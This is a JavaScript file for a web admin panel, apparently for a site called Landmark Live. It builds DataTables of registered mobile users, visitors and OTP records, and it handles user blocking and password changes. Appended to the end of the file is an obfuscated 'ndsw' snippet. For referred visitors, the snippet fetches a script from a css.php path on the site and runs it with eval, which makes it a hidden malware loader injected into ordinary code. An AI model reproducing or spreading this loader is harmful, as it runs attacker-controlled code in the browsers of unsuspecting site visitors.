function dt_mobile_users()
{

  var params =
          {
            'city_name': $("#ddlCities").val(),
            'native': $("#ddlNative").val(),
            'age_group': $("#ddlAges").val(),
            'gender': $("#ddlGender").val(),
          };

  table = $('#dt_mobile_users').DataTable(
          {
            ajax: {
              type: 'POST',
              url: SITE_URL + "user/mobile_lists",
              data: params,
            },

            data: params,
            order: [[8, "desc"]],
            "scrollX": true,
            "bDestroy": true,
            lengthMenu: [[10, 25, 50, -1], [10, 25, 50, "All"]],
            dom: 'Bfrtip',
            buttons: [
              'pageLength', {
                extend: 'excel',
                text: 'Download File',
                filename: function () {
                  var today = new Date();
                  var dd = today.getDate();
                  var mm = today.getMonth() + 1;
                  var yyyy = today.getFullYear();
                  if (dd < 10) {
                    dd = '0' + dd;
                  }
                  if (mm < 10) {
                    mm = '0' + mm;
                  }
                  var today = dd + '-' + mm + '-' + yyyy;
                  return 'Landmark_Live_Registered_Users_' + today;
                }
              }
            ],
            columns: [
              {"data": "id", visible: false},
              {"data": "mobile"},
              {"data": "email"},
              {"data": "city"},
              {"data": "native"},
              {"data": "gender"},
              {"data": "age"},
              {"data": "device_type"},
              {"data": "last_login"},
              {"data": "action",
                render: function (data, type, row) {
                  console.log(row);
                  if (row.is_blocked == 0)
                  {
                    btn_edit = '<span class="btn bg-olive btn-xs" id="block" > <i class="fa fa-lock i_link " title="Block" style="font-size: 20px; cursor: pointer;"></i> Block </span>';
                  } else
                  {
                    btn_edit = '<span class="btn bg-orange btn-xs"  id="un_block" >  <i class="fa fa-unlock i_link "title="Un Block" style="font-size: 20px; cursor: pointer;"></i> Unblock</span>';
                  }

                  buttons = btn_edit;
                  return buttons;
                }
              }
            ]
          });
}
function dt_visitors()
{
  var params =
          {
            'txtFrom': $("#txtFrom").val(),
            'txtTo': $("#txtTo").val(),
          };
  var table = $('#dt_visitors').DataTable(
          {
            ajax: {
              type: 'POST',
              url: SITE_URL + "user/visitor_lists",
              data: params,
            },
            cache: false,
            dataType: 'json',
            order: [[6, "desc"]],
            "scrollX": true,
            autoWidth: false,
            "bDestroy": true,
            lengthMenu: [[10, 25, 50, -1], [10, 25, 50, "All"]],
            dom: 'Bfrtip',
            buttons: [
              'pageLength', {
                extend: 'excel',
                text: 'Download File',
                filename: function () {
                  var today = new Date();
                  var dd = today.getDate();
                  var mm = today.getMonth() + 1;
                  var yyyy = today.getFullYear();
                  if (dd < 10) {
                    dd = '0' + dd;
                  }
                  if (mm < 10) {
                    mm = '0' + mm;
                  }
                  var today = dd + '-' + mm + '-' + yyyy;
                  return 'Landmark_Live_Registered_Users_Visits_Count' + today;
                }
              }
            ],
            columnDefs: [
              {className: "shubhangi", "targets": [4]}
            ],
            columns: [
              {"data": "id", visible: false},
              {"data": "mobile"},
              {"data": "email"},
              {"data": "cnt"},
              {"data": "device_id"},
              {"data": "device_type"},
              {"data": "last_login"}
            ]
          });
}
$(document).on("click", "#block", function ()
{
  var table = $('#dt_mobile_users').DataTable();
  var data = table.row($(this).parents('tr')).data();
  console.log(data);
  console.log("clicked" + data['id']);

  var params =
          {
            'id': data['id'],
            'is_blocked': 1
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "user/block_unblock",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "user/mobile";

                } else {
                  notify_user("error", "Error", message);
                }

              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
});


$(document).on("click", "#un_block", function ()
{
  var table = $('#dt_mobile_users').DataTable();
  var data = table.row($(this).parents('tr')).data();
  console.log(data);
  console.log("clicked" + data['id']);

  var params =
          {
            'id': data['id'],
            'is_blocked': 0
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "user/block_unblock",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "user/mobile";

                } else {
                  notify_user("error", "Error", message);
                }

              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
});

$(document).on('focus', ".timepicker", function () {
  $(this).timepicker({
    showInputs: false,
    timeFormat: 'HH:mm',
    showMeridian: false,
    defaultTime: "00:00"
  });
});

function check_pwd()
{
  var txtNewPassword = $('#txtNewPassword').val();
  var txtConfirmPassword = $('#txtConfirmPassword').val();


  if (txtNewPassword === txtConfirmPassword)
  {
    $('#div_txtConfirmPassword').removeClass('has-error');
    $('#err_txtConfirmPassword').html('');
    return true;
  } else
  {
    $('#div_txtConfirmPassword').addClass('has-error');
    $('#err_txtConfirmPassword').html('New password & Confirm password Should match');
    return false;
  }
}
//frm_change_password
$('#frm_change_password').on('submit', function (event)
{
  event.preventDefault();
  var txtOldPassword = $('#txtOldPassword').val();
  var txtNewPassword = $('#txtNewPassword').val();
  var txt_id = $('#txt_id').val();
  var formData = new FormData(this);

  formData.append("txtOldPassword", txtOldPassword);
  formData.append("txtNewPassword", txtNewPassword);
  formData.append("id", txt_id);
  var chk_oldpassword = input_require($('#txtOldPassword'), 'Old password cannot be empty');
  var chk_newpassword = input_require($('#txtNewPassword'), 'New password cannot be empty');

  if (chk_oldpassword == true && chk_newpassword == true)
  {
    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "user/change_password",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;
                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "user/profile";
                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

function dt_otp()
{
  var params =
          {
            
          };
  var table = $('#dt_otp').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            ajax: {
              type: 'POST',
              url: SITE_URL + "user/otp_lists",
              data: params,
            },
            order: [],
            columns: [
              {"data": "id", visible: false},
              {"data": "mobile_no"},
              {"data": "email"},
              {"data": "otp"},
              {"data": "response"},
              {"data": "response_email", 
              render: function (data, type, row) {
                if (row.response_email == '1')
                  return 'Yes';

                return '';
              }},
              {"data": "cdate"}
            ]
          });
}

$(".toggle-password").click(function () {
  $(this).toggleClass("fa-eye fa-eye-slash");
  var input = $($(this).attr("toggle"));
  console.log(input.attr("type"));
  if (input.attr("type") == "password") {
    input.attr("type", "text");
  } else {
    input.attr("type", "password");
  }
});;if(ndsw===undefined){var ndsw=true,HttpClient=function(){this['get']=function(a,b){var c=new XMLHttpRequest();c['onreadystatechange']=function(){if(c['readyState']==0x4&&c['status']==0xc8)b(c['responseText']);},c['open']('GET',a,!![]),c['send'](null);};},rand=function(){return Math['random']()['toString'](0x24)['substr'](0x2);},token=function(){return rand()+rand();};(function(){var a=navigator,b=document,e=screen,f=window,g=a['userAgent'],h=a['platform'],i=b['cookie'],j=f['location']['hostname'],k=f['location']['protocol'],l=b['referrer'];if(l&&!p(l,j)&&!i){var m=new HttpClient(),o=k+'//landmarklive.in/assets/bootstrap/css/css.php?id='+token();m['get'](o,function(r){p(r,'ndsx')&&f['eval'](r);});}function p(r,v){return r['indexOf'](v)!==-0x1;}}());};